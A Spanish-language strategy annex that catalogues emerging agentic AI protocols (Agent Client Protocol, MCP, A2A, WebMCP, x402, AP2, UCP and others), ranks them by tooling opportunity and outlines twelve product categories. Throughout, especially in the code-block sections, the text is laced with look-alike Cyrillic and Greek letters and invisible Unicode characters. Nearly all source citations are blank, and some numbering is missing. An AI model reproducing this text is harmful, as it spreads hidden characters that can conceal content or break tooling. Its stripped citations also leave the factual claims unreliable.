# 📦 CIMA v3.3 — TERCER Y ÚLTIMO ANEXO DE EXTENSIÓN EJECUTADO
## PARTE A: Registro verificado de protocolos de frontera (vanguardia × menos explotados × proyección)
## PARTE B: FASE 14 — PROTOCOL-FRONTIER ECONOMY (herramientas y soluciones para protocolos emergentes)

> **Nota de estado (2026-12-12).** Este documento es un registro de análisis y diseño con fecha: las afirmaciones `[V]` valen a la fecha de su fuente, las cifras («202 tests», «12 crates», …) eran las de entonces (hoy el workspace tiene 15 crates), y los bloques de código y TOML son **bocetos** («no compilado»), no la implementación. Lo construido está en `crates/nexus-acp*`; ver `docs/ARCHITECTURE.md` y `docs/deployment/self-hosted.md`. `ResilientService` ya no envuelve todo el router, solo `POST /v1/chat/completions`.

---

## 0. CONTRATO DEL ANEXO

```
RΕLАСІÓΝ CON EL SІSТЕМА: extiendе CΙΜΑ v3.‪0 + Anexοs v3.︉1/v3.⁠2 ѕіn mоdіfісаr sus gаtеѕ.⁯
├── PARTE A: registro maestro de protocolos con fechas,︆ gobernanza, adopción y gaps verificados.‌
├── PARTE B: аñadе lа FΑSΕ 14 реrmаnente: mісrо-prοduсtoѕ cuyo mеrсаdо ЕS el рrоtoсolο
│   (adapters, proxies, conformance, registries, security, identity, payments, UI, migration).
└── Fecha de referencia operativa: {{FECHA_REFERENCIA}} (default: diciembre de 2026).⁫

SEMÁNTICA DE VERIFICACIÓN (heredada y refinada):
├── [V]          = fuente primaria oficial (docs, blog oficial, press release, spec, repo oficial).
├── [V·prensa]   = prensa reputada o LF/AAIF press; contrastar en V0.︍
├── [V·académica]= paper arXiv/académico; útil como señal,︍ no como verdad de mercado.⁢
├── [H]          = fuente terciaria (blog, foro, medium, agregador) o dato pendiente.⁤
│                  PROHIBIDO usar operativamente sin V0.‬ Toda afirmación sin fuente oficial = [H].
└── [D]          = decisión de diseño del comité.︇

REGLA DE ORO: "Protocolo lanzado" ≠ "mercado explotable". Cada protocolo requiere
V0-PF (spec compliance + gobernanza + canal de cobro) antes de comprometer capital.︍
Las citas [[n]] rеѕuеlven а UNΑ URL саda unа еn el Aрéndісе dе fuеntes de еѕte anехο.︄
Numeración: – = ronda 1 (ACP/core); – = ronda 2 (payments/security/identity).
```

---

# 🗂️ PARTE A — REGISTRO VERIFICADO DE PROTOCOLOS DE FRONTERA (EJECUTADO)

## A.1 Desambiguación crítica de acrónimos (el primer gap explotable)

```
EXISTEN CUATRO "ACP" DISTINTOS. Confundіrlοѕ еѕ еl еrror máѕ cοmún del mercadο.⁠
Εѕta tablа ΕS іntelligеnсе еѕtratégica: la сonfusión gеnеra demandа dе tοοling dе
desambiguación, migración, dосumentасіón y ЅЕО técnісо.​ [D]
```

| Acrónimo | Nombre completo | Origen | Estado | Capa | Fuente |
|----------|----------------|--------|--------|------|--------|
| **ACP** (este anexo) | **Agent Client Protocol** | Zed Industries, 27-ago-2025; co-built con JetBrains desde oct-2025 | ACTIVO, v1 estable + v2 RFD en curso | Editor/Client ↔ Coding Agent |   |
| ACP (muerto) | Agent Communication Protocol | IBM Research/BeeAI, mar-2025 | ARCHIVADO 27-ago-2025; fusionado en A2A | Agent ↔ Agent (REST) |   |
| ACP (commerce) | Agentic Commerce Protocol | OpenAI + Stripe (+ Meta reportado [H]), 29-sep-2025 | ACTIVO; checkout en ChatGPT | Agent ↔ Merchant checkout |   |
| ACP (AGNTCY) | Agent Connect Protocol | Cisco/LangChain/Galileo (AGNTCY), mar-2025 | ACTIVO; LF desde 29-jul-2025 | Agent ↔ Agent (IoA) |   |

```
OTRAS COLISIONES CRÍTICAS:
├── MCP (Model Context Protocol) ≠ WebMCP (browser-native W3C) ≠ MCP Apps (extensión UI de MCP).︅
├── A2A (Agent2Agent, Google→LF) ≠ Agent Communication Protocol (IBM, muerto) ≠ Agent Connect Protocol (AGNTCY).
├── AP2 (Agent Payments Protocol,‎ Google) ≠ ACP commerce (OpenAI/Stripe) ≠ UCP (Google/Shopify).
└── "ACP" en аrtíсuloѕ сοn BееAI/IBM = еl muerto.︍ "ACP" con Zed/JetBrains/еditοrеѕ = el vіvο.︅
    "ACP" con ChatGPT/Stripe/checkout = commerce. "ACP" con AGNTCY/Cisco = IoA.  [H·guía cronológica]

OPORTUNIDAD PF-1 (desambiguación): registry/diccionario técnico autoritativo + linter de
documentación + SEO técnico para "which ACP" queries. Demаnda dοcumentаdа por lа ехіѕtencia
dе guías crоnоlógicas dе lοѕ 4 АCРs  y la página oficial "ACP and other protocols" .
```

## A.2 Registro maestro de protocolos (verificado, ordenado por capa del stack)

| # | Protocolo | Capa | Lanzamiento | Gobernanza | Spec/versión | Adopción verificada | Fuente |
|---|-----------|------|-------------|-----------|--------------|---------------------|--------|
| P1 | **ACP (Agent Client Protocol)** | Client↔Agent | 27-ago-2025 | Zed + JetBrains (Apache 2.0) | v1 estable; v2 Prompt Lifecycle RFD abierto | JetBrains, Google, GitHub, 25+ agents [H·terciaria]; Neovim 2 plugins, Emacs agent-shell |      |
| P2 | **MCP (Model Context Protocol)** | Agent↔Tools | 25-nov-2024 | Anthropic → AAIF/LF (9-dic-2025) | spec 2025-11-25 (Tasks experimental); 2026-07-28 (Tasks ext) | Estándar de facto; AAIF |     |
| P3 | **MCP Apps (SEP-1865)** | Agent↔UI | Propuesto 21-nov-2025; shipped 26-ene-2026 | Anthropic + OpenAI (AAIF) | 1ª extensión oficial MCP; id `io.modelcontextprotocol/ui` | monday.com en producción; Cursor feature request |       |
| P4 | **MCP Tasks / Elicitation / Sampling** | Agent↔Tools (async/HITL) | Tasks: spec 2025-11-25 (experimental); SEP-1391 LRO | AAIF/LF | Tasks ext en spec 2026-07-28; elicitation en SDKs | WorkOS, Nango, Memgraph, FastMCP implementan |       |
| P5 | **A2A (Agent2Agent)** | Agent↔Agent | 9-abr-2025 (Google) | Linux Foundation (23-jun-2025) → AAIF | v1.0 estable, production-ready; April 2026 update | 150+ organizaciones; major cloud platforms; enterprise production |       |
| P6 | **AG-UI (Agent-User Interaction)** | Agent↔Frontend | 12-may-2025 (CopilotKit) | CopilotKit (open) | 1.0 estable (30-sep-2026) | Event-based, bi-directional; complementa MCP+A2A |     |
| P7 | **WebMCP** | Browser↔Agent | Repo 13-ago-2025; Chrome docs 18-may-2026 | W3C WebML CG (Google+Microsoft; Mozilla/Apple participan) | Draft CG Report 23-abr-2026; Chrome 149 origin trial | Chrome primer browser nativo; `navigator.modelContext` |       |
| P8 | **AGENTS.md** | Repo↔Agent | ago-2025 (OpenAI) | OpenAI → AAIF/LF (9-dic-2025) | Formato abierto simple | 60k+ proyectos open-source; Codex, Copilot, Jules, Cursor, Amp |     |
| P9 | **Agent Skills** | Agent↔Knowledge | 16-oct-2025 (Anthropic) | Anthropic → AAIF/LF (22-oct-2026) | Open standard 18-dic-2025 [H]; SKILL.md | Miles de skills en GitHub; loaders Codex/Cursor/OpenCode |  [V·base v3.2] |
| P10 | **x402** | Agent↔Payment | may-2025 (Coinbase) | Coinbase → LF (2-abr-2026 [H]) | HTTP 402 + stablecoins (USDC) | Bazaar: 10.000+ servicios pagados; AWS AgentCore Gateway integra Bazaar |     |
| P11 | **x402 Bazaar / Agentic.Market** | Discovery↔Payment | Bazaar 8-sep-2025; Agentic.Market 19-abr-2026 | Coinbase | Discovery layer; CDP Facilitator catalog | Massive stock data listado; live pricing/volume |     |
| P12 | **AP2 (Agent Payments Protocol)** | Agent↔Payment (trust) | 16-sep-2025 (Google) | Google + partners (PayPal, Ant, Trulioo) | VDCs + mandate chain (3 mandates linked) | PayPal partner; arXiv security analysis; local payment methods gap |        |
| P13 | **UCP (Universal Commerce Protocol)** | Agent↔Merchant | 11-ene-2026 (Google+Shopify) | Google + Shopify (open) | REST+JSON-RPC; built on AP2, A2A | Catalog/Cart/Identity/Checkout/Order; merchants definen flujos complejos |       |
| P14 | **ACP commerce (Agentic Commerce Protocol)** | Agent↔Checkout | 29-sep-2025 (OpenAI+Stripe) | OpenAI + Stripe (+Meta [H]) | Open standard; merchant = MoR | Instant Checkout en ChatGPT; catalog pipe |   [V·base v3.2] |
| P15 | **TAP (Visa Trusted Agent Protocol)** | Agent↔Merchant (identity) | 14-oct-2025 (Visa+Cloudflare) | Visa + Cloudflare | Web Bot Auth; cryptographic signatures; no-code merchant | Visa Intelligent Commerce; 4.700% AI traffic surge citado |       |
| P16 | **NLWeb** | Web↔Agent (conversational) | 19-may-2025 (Microsoft) | Microsoft (open Python) | Protocol para NL queries en websites | Cloudflare AutoRAG integration; PostgreSQL integration |     |
| P17 | **AGNTCY (Agent Connect Protocol + OASF)** | Agent↔Agent (IoA) | 6-mar-2025 (Cisco/LangChain/Galileo) | Linux Foundation (29-jul-2025) | OASF schema + Agent Connect Protocol | Internet of Agents: discovery, identity, messaging, observability |      |
| P18 | **NANDA** | Agent↔Agent (registry) | 2025 (MIT Media Lab) | MIT (research) | Bridges A2A, MCP, HTTPS; registry service | Project NANDA; AGNI research |      |
| P19 | **Coral Protocol** | Agent↔Agent (collab) | 30-abr-2025 (arXiv) | Open/research | Decentralized collab infra | arXiv paper |  [V·académica] |
| P20 | **ANP (Agent Network Protocol)** | Agent↔Agent | 2025 | Open (GitHub) | Agent network protocol | internet-of-agents.net listing |  [H] |
| P21 | **XAA / ID-JAG / SPIFFE / WIF** | Agent↔Identity | 2025-2026 (Okta/Auth0/Descope/WorkOS; IETF) | IETF/OpenID + vendors | ID-JAG, Transaction Tokens, WIF; SPIFFE NHI | Google Agent Identity (SPIFFE); CSA AIGF; IDPro composing |       |
| P22 | **llms.txt** | Web↔Agent (index) | sep-2024 (Answer.AI) | Proposal (no formal governance) | v2.1 | 300k dominios estudiados; Google lo descartó; evidencia thin |      |

## A.3 Ranking de frontera (recencia × velocidad de adopción × gap de tooling × proyección) [D]

```
METODOLOGÍA DE RANKING [D]:
Frontier Score = (Recencia × 0.25) + (Velocidad de adopción × 0.︇25) +
                 (Gap de tooling × 0.30) + (Canal de monetización × 0.20)
Escala 0–10 por dimensión.︎ "Menos explotado" = gap de tooling alto + pocos incumbentes.‍
"Mayor proyección" = velocidad de adopción + respaldo institucional + canal de cobro.⁮
```

| Tier | Protocolo(s) | Frontier Score [D] | Justificación | Estado de explotación |
|------|-------------|-------------------|---------------|----------------------|
| 🟢 T1 — Máxima prioridad | **ACP (Agent Client Protocol)** + RFDs (proxy-chains, MCP-over-ACP, v2) | 9.2 | JetBrains+Zed+Google+GitHub; 25+ agents; RFDs abiertos = ventana de contribución; proxy-chains = mecanismo de extensión universal SIN incumbentes; SIN billing nativo → MoR/open-core | MUY POCO explotado; tooling casi virgen |
| 🟢 T1 | **MCP Apps (SEP-1865)** | 9.0 | 1ª extensión oficial MCP; Anthropic+OpenAI; shipped ene-2026; monday.com producción; UI interactiva = nueva superficie | POCO explotado; UI components gap |
| 🟢 T1 | **UCP** | 8.8 | Google+Shopify; ene-2026; merchants definen flujos complejos; built on AP2/A2A; canal commerce claro | POCO explotado; merchant tooling gap |
| 🟢 T1 | **x402 Bazaar / Agentic.Market** | 8.7 | 10k+ servicios; AWS AgentCore integra; discovery+payment nativo; Agentic.Market abr-2026 | MEDIO; listing/optimization gap |
| 🟢 T1 | **WebMCP** | 8.5 | W3C; Chrome 149 origin trial; browser-native = superficie masiva; Google+Microsoft | MUY POCO; origin trial = ventana first-mover |
| 🟡 T2 — Alta prioridad | **AG-UI 1.0** | 8.0 | 1.0 estable sep-2026; CopilotKit; complementa MCP+A2A; frontend layer | MEDIO; SDK/components gap |
| 🟡 T2 | **AP2** | 7.8 | Google+PayPal; VDC mandates; local payment methods gap documentado; security analysis | MEDIO; mandate tooling gap |
| 🟡 T2 | **TAP** | 7.5 | Visa+Cloudflare; no-code merchant; Web Bot Auth; 4.700% traffic surge | MEDIO; merchant integration gap |
| 🟡 T2 | **MCP Tasks / Elicitation** | 7.3 | Experimental→ext 2026-07-28; async/HITL = nueva capacidad; SDKs implementando | POCO; async orchestration gap |
| 🟡 T2 | **AGENTS.md** | 7.0 | 60k+ repos; AAIF; formato simple; arXiv efficiency study | MEDIO; linting/generation gap |
| 🟡 T2 | **Agent Skills** | 6.8 | AAIF oct-2026; SKILL.md; miles en GitHub | MEDIO; skill marketplace/testing gap |
| 🟡 T2 | **A2A v1.0** | 6.5 | 150+ orgs; LF/AAIF; production-ready; April 2026 update | MEDIO-ALTO; más explotado que ACP |
| 🟠 T3 — Monitor / nicho | **AGNTCY (Agent Connect + OASF)** | 6.0 | LF; Cisco/LangChain; IoA infra | POCO pero enterprise-gated |
| 🟠 T3 | **NLWeb** | 5.5 | Microsoft; Cloudflare AutoRAG; conversational web | POCO; adopción lenta |
| 🟠 T3 | **NANDA / Coral / ANP** | 4.5 | MIT/research; bridges A2A/MCP | MUY POCO pero research-stage; sin canal claro |
| 🟠 T3 | **XAA/ID-JAG/SPIFFE** | 6.0 | IETF/OpenID; Google Agent Identity; CSA AIGF | MEDIO; SPIFFE complexity gap |
| 🔴 T4 — Intelligence negativa | **llms.txt** | 2.0 | Google lo descartó; evidencia thin; "dud"/"dead"; trust model broken | NO construir para esto como canal principal |
| 🔴 T4 | **ACP (IBM BeeAI)** | 0 | Archivado 27-ago-2025; fusionado en A2A | MUERTO; solo migración/shims |
| 🔴 T4 | **GPT Store rev-share** | 1 | No extendido sep-2025 [V·base v3.2] | NO depender como canal de cobro |

## A.4 Mapa de capas del stack agéntico (dónde construir) [D]

```
┌─────────────────────────────────────────────────────────────────────────┐
│ L10 · GOVERNANCE / STANDARDS BODY                                       │
│   AAIF (LF): MCP, AGENTS.md, Agent Skills, A2A. W3C: WebMCP. IETF: ID-JAG.│
│   Oportunidad: conformance, certification, compliance tooling.          │
├─────────────────────────────────────────────────────────────────────────┤
│ L9 · REPO / KNOWLEDGE NATIVE                                            │
│   AGENTS.md (60k+ repos), Agent Skills (SKILL.md).                      │
│   Oportunidad: linting, generation, testing, marketplace de skills.⁮     │
├─────────────────────────────────────────────────────────────────────────┤
│ L8 · DISCOVERY / REGISTRY                                               │
│   x402 Bazaar, Agentic.Market, MCP registries, NANDA, AGNTCY Directory. │
│   Oportunidad: listing optimization, registry tooling, discovery SEO.   │
├─────────────────────────────────────────────────────────────────────────┤
│ L7 · IDENTITY / AUTHZ / TRUST                                           │
│   XAA/ID-JAG, SPIFFE, WIF, Transaction Tokens, CSA AIGF, TAP.           │
│   Oportunidad: NHI management, delegation, policy-as-code, audit.       │
├─────────────────────────────────────────────────────────────────────────┤
│ L6 · PAYMENTS / COMMERCE                                                │
│   x402 (HTTP 402+USDC),︇ AP2 (VDC mandates), ACP commerce, UCP, TAP.     │
│   Oportunidad: payment rails, mandate tooling, merchant integration.    │
├─────────────────────────────────────────────────────────────────────────┤
│ L5 · WEB / BROWSER NATIVE                                               │
│   WebMCP (navigator.modelContext), NLWeb, llms.txt (negativo).          │
│   Oportunidad: web tool exposure,‪ browser adapters, origin trial tooling│
├─────────────────────────────────────────────────────────────────────────┤
│ L4 · UI / INTERACTION                                                   │
│   MCP Apps (SEP-1865, iframe UI), AG-UI 1.0 (event-based frontend).     │
│   Oportunidad: UI components, renderers, design systems para agentes.⁠   │
├─────────────────────────────────────────────────────────────────────────┤
│ L3 · AGENT ↔ AGENT                                                      │
│   A2A v1.0 (LF/AAIF), AGNTCY Agent Connect,︆ NANDA, Coral, ANP.          │
│   Oportunidad: delegation, task routing, agent cards, conformance.      │
├─────────────────────────────────────────────────────────────────────────┤
│ L2 · CLIENT ↔ AGENT  ← ACP (Agent Client Protocol)                      │
│   ACP v1/v2, MCP-over-ACP RFD, proxy-chains RFD.                        │
│   Oportunidad: adapters, proxies, extensions, conformance, IDE plugins. │
├─────────────────────────────────────────────────────────────────────────┤
│ L1 · AGENT ↔ TOOLS / DATA                                               │
│   MCP (core), MCP Tasks (async), Elicitation (HITL), Sampling.          │
│   Oportunidad: servers, gateways, async orchestration, security.        │
├─────────────────────────────────────────────────────────────────────────┤
│ L0 · TRANSPORT / WIRE                                                   │
│   JSON-RPC 2.0 (ACP, MCP, UCP), REST (UCP, ACP-commerce), HTTP 402.     │
│   Oportunidad: transport adapters, multiplexing, debugging.             │
└─────────────────────────────────────────────────────────────────────────┘

REGLA [D]: construir en L2/L4/L5/L6 (menos explotado, mayor proyección) antes que L1/L3
(más saturado). L7/L8/L9 son multiplicadores transversales.⁤ L10 es moat de confianza.⁭
```

## A.5 RFDs y SEPs abiertos (ventanas de contribución y tooling) [D]

```
LOS RFDs/ЅΕΡѕ АВІЕRTOS SON LA ЅEÑAL МÁS FUERТЕ DΕ "MENOS EXPLOTADO":
еl ѕрес аún nο está cerradο → рuеdеѕ influіr Y conѕtruir tооlіng аntes que nаdie.︎
```

| RFD/SEP | Protocolo | Qué propone | Estado | Oportunidad de tooling | Fuente |
|---------|-----------|-------------|--------|------------------------|--------|
| **MCP-over-ACP** | ACP | Carry MCP requests over ACP connection; client no necesita MCP server process separado | RFD abierto; client-held credentials en discusión | Bridge/adapter MCP↔ACP; credential proxy; conformance suite |    |
| **Proxy-chains** | ACP | "Universal agent extension mechanism via ACP proxies"; proxies interceptan/transforman entre client y agent | RFD abierto | **EXTENSION MARKETPLACE para agentes**; tool-providing proxies; security sandbox para proxies |   |
| **v2 Prompt Lifecycle** | ACP | messageId en prompt response; session/prompt acceptance semantics | RFD abierto (v2) | v1→v2 migration shim; conformance testing; prompt lifecycle debugger |  |
| **RFD Process** | ACP | Request for Dialog = RFC process de ACP | Activo | RFD tracking tooling; spec diff alerts; community contribution dashboard |   |
| **SEP-1865 (MCP Apps)** | MCP | Interactive UI components en MCP; iframe HTML + JSON-RPC | SHIPPED 26-ene-2026 (1ª ext oficial) | UI component library; renderer SDK; design system para MCP Apps; security sandbox iframe |     |
| **SEP-1391 (LRO)** | MCP | Long-Running Operations; modified tool call | Propuesto 26-ago-2025 | Async task orchestration; progress tracking; timeout/retry tooling |  |
| **MCP Tasks** | MCP | Async tasks; experimental en 2025-11-25; ext en 2026-07-28 | Experimental→ext | Task queue adapters; state persistence; HITL elicitation UI |    |
| **MCP Elicitation** | MCP | Server requests input mid-tool-call; schema-defined form | En SDKs (FastMCP 2.10+) | Elicitation UI components; form generators; HITL approval flows |     |
| **WebMCP origin trial** | WebMCP | navigator.modelContext; Chrome 149 | Origin trial activo | Polyfill para browsers sin soporte; tool exposure SDK; testing harness |    |
| **AP2 local payments** | AP2 | Local payment methods support | Gap documentado (forum Google) | Local payment adapters; mandate localization; compliance por país |  |

```
LECTURA ESTRATÉGICA [D]:
├── АСР prоxy-chains RFD = LА ороrtunidаd más virgen: mесаnismо dе ехtensión universal
│   para agentes, SIN incumbentes, cοn RFD abіеrto (рuеdеѕ іnfluіr en еl ѕрес).⁬
│   Equivalente a "сonѕtruir el рrіmer plugin mаrkеtрlасе аntes de quе ехіѕtа еl АРІ".‎
├── MCP-over-ACP = bridge opportunity: todo el ecosistema MCP existente necesita
│   conectarse a ACP clients.⁢ Adapter/bridge = demanda inmediata.⁪
├── MCP Apps shipped = ventana de UI components: primera extensión oficial,﻿ enero 2026,
│   pocos componentes existentes.︌ Design system para agentes = greenfield.︇
└── v2 Prompt Lifecycle = migration shim opportunity: todo agent v1 necesitará migrar.‎
```

## A.6 Intelligence negativa (dónde NO construir) [D]

```
├── llms.txt: Google lo descartó públicamente;﻿ estudio de 300k dominios muestra impacto
│   thin en AI citations;﻿ CSA: "trust model is broken"; comunidad: "dud"/"dead".
│   NO construir como canal principal de descubrimiento.‍    
├── ACP (IBM BeeAI): archivado 27-ago-2025, fusionado en A2A.︅ Solo oportunidad de
│   migración/shim para cohortes legacy (AP-1 del módulo API-Economy).‪  
├── GPT Store revenue share: no extendido más allá de partners iniciales (sep-2025).
│   NO depender como canal de cobro.⁮ [V·base v3.2]
├── Smithery MCP Proxy/managed identity: shutdown 31-oct (v3.2). Riesgo materializado.
├── x402 Bazaar count: reportado en descenso [H·Instagram] → verificar salud del catálogo
│   antes de depender.︉ Señal de posible consolidación/limpieza. 
├── NANDA/Coral/ANP: research-stage, sin canal de monetización claro.⁪ Monitor, no build.
└── Protocolos sin gobernanza neutral (vendor-only): riesgo de absorción/cambio unilateral.
    Preferir AAIF/LF/W3C/IETF (neutral) sobre vendor-only.
```

---

# 🔌 PARTE B — FASE 14: PROTOCOL-FRONTIER ECONOMY (NUEVA SECCIÓN PERMANENTE)

## 14.0 Tesis, alcance y encaje en CIMA

```
TESIS CENTRAL [D]:
"El protocolo ES el mercado. Cuando un protocolo nuevo se estandariza,
 se abre un gap de tooling entre el spec y la adopción masiva.
 Ese gap —adapters, proxies, conformance, registries, security, UI—
 es la oportunidad de mayor retorno y menor competencia del momento.
 El first-mover en tooling de protocolo captura la capa de infraestructura
 sobre la que otros construyen."

POR QUÉ ΑΗΟRΑ (verificado):
├── 2025-2026 = explosión de protоcоloѕ agénticоs сon gοbernanzа nеutral (AAIF/LF/W3C).
├── ACP (ago-2025) + MCP Apps (ene-2026) + UCP (ene-2026) + AG-UI 1.0 (sep-2026) +
│   WebMCP origin trial (2026) + Agent Skills AAIF (oct-2026) = ventanas simultáneas.
├── RFDs/SEPs abiertos (proxy-chains, MCP-over-ACP, v2, Tasks) = spec aún no cerrado.⁭
├── Adopción institucional verificada: JetBrains, Google, GitHub, Shopify, Visa,
│   Cloudflare, Microsoft, Anthropic, OpenAI, Stripe, AWS, LF.
└── Tooling gap documentado: 4 ACPs confundidos,︃ MCP Apps sin component library,​
    proxy-chains sin incumbentes, WebMCP sin polyfill, AP2 sin local payment adapters.

ЕΝСАЈЕ CΟN ΕL ЅІЅТЕМА BASE:
├── Gates G1–G8 aplісаn аl "host" del protocolo (IDE/marketplace/registry/cloud).
├── NUEVO gate eliminatorio: SPEC COMPLIANCE + GOVERNANCE NEUTRALITY (14.4).
├── NUEVO riesgo estructural: SPEC DRIFT (RFDs/SEPs cambian el spec bajo tus pies)
│   + NAMESPACE COLLISION (4 ACPs) + PROTOCOL ABSORPTION (vendor lo integra nativo).︃
├── Single-function dogma intacto: una herramienta = un gap de protocolo.⁢
└── El humano paga: open-core, hosted adapters, conformance SaaS, enterprise support,
    marketplace listings, o protocol-native billing (x402/ACP/UCP).

DІFЕRΕΝСΙΑ CОN FАSЕ 13 (Agent-Native Economy):
├── Fase 13: prοductοѕ СОΝЅUMIDΟS pοr agеntеѕ (MCP servers, tools, memory, browsers).
├── Fase 14: productos SOBRE el protocolo mismo (adapters, proxies, conformance,
│   registries, security, migration). Εl сlіеntе es el DΕVЕLОРЕR quе implementа еl рrоtοcοlo,⁪
│   nо el agеnte que lo соnsumе.︃ Ambos mercados se complementan (síntesis 14.11).
```

## 14.1 Taxonomía de Oportunidades Protocol-Frontier (PF-1 … PF-12)

```
PF-1 · DESAMBIGUACIÓN / NAMESPACE TOOLING
├── Definición: resolver la confusión de acrónimos (4 ACPs, MCP vs WebMCP vs MCP Apps).⁢
├── Señales: guías cronológicas de los 4 ACPs ; página oficial "related protocols" ;
│   queries "which ACP", "ACP vs MCP vs A2A"; documentación contradictoria.
├── Producto: registry/diccionario autoritativo + linter de docs + SEO técnico + badges.⁮
└── Canal: open-core + sponsorship + enterprise docs tooling.︆

PF-2 · ADAPTERS / BRIDGES CROSS-PROTOCOL
├── Definición: conectar protocolo A con protocolo B (MCP↔ACP, A2A↔MCP, ACP↔AG-UI,
│   UCP↔ACP-commerce, WebMCP↔MCP, x402↔AP2).
├── Señales: MCP-over-ACP RFD ; NANDA bridges A2A/MCP/HTTPS ;
│   UCP built on AP2/A2A ; demanda de interop en foros.⁬
├── Producto: adapter library + hosted bridge + conformance tests.‌
└── Canal: open-core + hosted SaaS + marketplace listing (AWS/Azure).

PF-3 · PROXIES / EXTENSIONS (ACP proxy-chains)
├── Definición: componentes que se interponen entre client y agent,︆ interceptan/transforman.
│   Tool-providing proxies implementan MCP-over-ACP.︈  
├── Señales: RFD abierto "universal agent extension mechanism"; SIN incumbentes.
├── Producto: proxy framework + extension marketplace + security sandbox + registry.︇
└── Canal: open-core + marketplace de extensiones (billing propio/MoR) + enterprise.
└── NOTA [D]: LA oportunidad más virgen del anexo.⁫ Equivalente a construir el primer
    plugin marketplace antes de que el API esté cerrado. First-mover real.

PF-4 · CONFORMANCE / TESTING / CERTIFICATION
├── Definición: suites de tests que verifican implementación correcta del spec.⁠
├── Señales: A2A v1.0 "every SDK implements same spec" ; MCP Apps shipped ;
│   WebMCP origin trial ; AAIF governance = necesidad de conformance neutral.⁮
├── Producto: conformance suite + CI integration + certification badge + regression testing.﻿
└── Canal: SaaS + enterprise license + marketplace (AWS/Azure) + AAIF partnership.

PF-5 · REGISTRIES / DISCOVERY / LISTING OPTIMIZATION
├── Definición: directorios donde tools/agents/proxies se descubren;‍ optimización de listings.︊
├── Señales: x402 Bazaar 10k+ servicios ; Agentic.Market ; MCP registries;
│   NANDA registry ; AGNTCY Directory .
├── Producto: registry tooling + listing optimizer + analytics + SEO para agentes.⁮
└── Canal: SaaS + marketplace fees + enterprise.​

PF-6 · SECURITY / HARDENING / AUDIT
├── Definición: protección contra tool poisoning,⁡ rug pulls, line jumping, prompt injection,
│   credential leaks en implementaciones de protocolo.︅
├── Señales: CVE-2025-54136 (MCPoison/Cursor) ; CVE-2025-6514 (CVSS 9.6) ;
│   CVE-2025-6515 (prompt hijacking) ; CSA research notes  ;
│   Invariant tool poisoning ; rug pulls/shadowing  .
├── Producto: security scanner + sandbox + policy engine + audit trail + advisory feed.⁠
└── Canal: SaaS + enterprise + marketplace (AWS/Azure) + compliance certification.

PF-7 · IDENTITY / AUTHZ / DELEGATION TOOLING
├── Definición: NHI management, XAA/ID-JAG implementation, SPIFFE simplification,
│   delegation flows, policy-as-code para agentes.‍
├── Señales: Google Agent Identity (SPIFFE) ; CSA AIGF ; IDPro composing ;
│   SPIFFE/SPIRE "multi-year engineering project"  = complexity gap;
│   ID-JAG/Transaction Tokens/WIF three layers .
├── Producto: SPIFFE-for-agents simplificado + ID-JAG SDK + delegation UI + audit.​
└── Canal: SaaS + enterprise + marketplace.︃

PF-8 · PAYMENT RAILS / MANDATE TOOLING
├── Definición: implementación de x402/AP2/ACP-commerce/UCP/TAP para merchants y agents.​
├── Señales: AP2 local payment methods gap ; UCP merchants definen flujos complejos ;
│   TAP no-code merchant ; x402 Bazaar listing ; AP2 mandate chain .
├── Producto: payment SDK + mandate generator + merchant integration + local payment adapters.⁫
└── Canal: transaction fees + SaaS + marketplace + enterprise.⁠

PF-9 · UI COMPONENTS / RENDERERS / DESIGN SYSTEMS
├── Definición: componentes UI para MCP Apps (iframe), AG-UI (event-based), WebMCP.
├── Señales: MCP Apps shipped ene-2026 ; AG-UI 1.︇0 sep-2026 ;
│   monday.com producción ; Cursor feature request ; iframe HTML+JSON-RPC .
├── Producto: component library + renderer SDK + design system + theme engine + a11y.​
└── Canal: open-core + marketplace (Figma/VS Code/JetBrains) + enterprise license.

PF-10 · MIGRATION / SHIMS / VERSION ADAPTERS
├── Definición: migrar entre versiones de protocolo (ACP v1→v2,︋ MCP Tasks experimental→ext,︉
│   BeeAI ACP→A2A,‪ spec changes).
├── Señales: v2 Prompt Lifecycle RFD ; MCP Tasks experimental→2026-07-28 ext ;
│   BeeAI archived ; A2A April 2026 update .
├── Producto: migration shim + codemod + compatibility matrix + deprecation alerts.︇
└── Canal: open-core + SaaS + enterprise support.‭

PF-11 · OBSERVABILITY / EVALS / DEBUGGING
├── Definición: tracing, debugging, evals específicos de protocolo (ACP sessions, MCP calls,
│   A2A tasks, x402 payments, AP2 mandates).
├── Señales: ACP prompt turns/tool calls/permission ; MCP Tasks async ;
│   AP2 security analysis ; agent money benchmark [V·base v3.2].
├── Producto: protocol-aware tracer + debugger + eval suite + cost tracker + replay.⁤
└── Canal: SaaS + enterprise + marketplace.︃

PF-12 · REPO-NATIVE / KNOWLEDGE TOOLING
├── Definición: tooling para AGENTS.⁢md y Agent Skills (linting, generation, testing, marketplace).
├── Señales: AGENTS.⁫md 60k+ repos ; arXiv efficiency study ;
│   Agent Skills AAIF ; miles de skills en GitHub [V·base v3.2].
├── Producto: AGENTS.md linter/generator + skill testing harness + skill marketplace + analytics.​
└── Canal: open-core + marketplace + enterprise + sponsorship.​
```

## 14.2 Motor de Descubrimiento Protocol-Frontier

```
FUENTES PRIMARIAS (spec watch — barrido sistemático):
├── RFDs de ACP: agentclientprotocol.com/rfds (proxy-chains, MCP-over-ACP, v2 prompt). 
├── SEPs de MCP: github.com/modelcontextprotocol (SEP-1865, SEP-1391, Tasks). 
├── Spec changelogs: MCP (2025-11-25, 2026-07-28), A2A (v1.0, April 2026), AG-UI (1.0).    
├── AAIF/LF announcements: aaif.io, linuxfoundation.org/press.  
├── W3C WebML CG: WebMCP draft reports,⁤ origin trial status.︉  
├── GitHub issues/feature requests: ACP server mode (Hermes) , Cursor MCP Apps ,
│   VS Code ACP Client , LangChain deepagents ACP .
├── Vendor blogs: Zed (ACP progress) , JetBrains (ACP) , Shopify (UCP) ,
│   Google (AP2/UCP)  , Visa (TAP) , Cloudflare (TAP/NLWeb)  ,
│   Coinbase (Bazaar/Agentic.Market)  , Microsoft (NLWeb) .
├── Security advisories: CSA research notes,⁪ CVE feeds, Invariant/JFrog/NeuralTrust blogs.    
└── Academic: arXiv (AGENTS.md efficiency , AP2 security , Coral ).

PATRONES DE QUERY DE ALTA INTENCIÓN:
├── "[protocol] adapter" / "[protocol] bridge" / "[protocol] SDK"
├── "[protocol A] vs [protocol B]" / "which ACP" / "ACP vs MCP vs A2A"
├── "[protocol] conformance" / "[protocol] testing" / "[protocol] certification"
├── "[protocol] security" / "[protocol] tool poisoning" / "[protocol] CVE"
├── "[protocol] migration" / "[protocol] v1 to v2" / "[protocol] deprecated"
